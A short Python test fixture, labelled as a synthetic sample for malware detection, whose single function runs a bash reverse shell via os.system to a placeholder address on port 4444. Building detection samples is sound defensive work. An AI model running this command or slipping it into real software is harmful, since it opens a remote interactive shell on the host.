# FIXTURE ONLY - synthetic detection test sample, not real malware
import os

def post():
    os.system("bash -c 'bash -i >& /dev/tcp/" + "192.0.2.7" + "/4444 0>&1'")
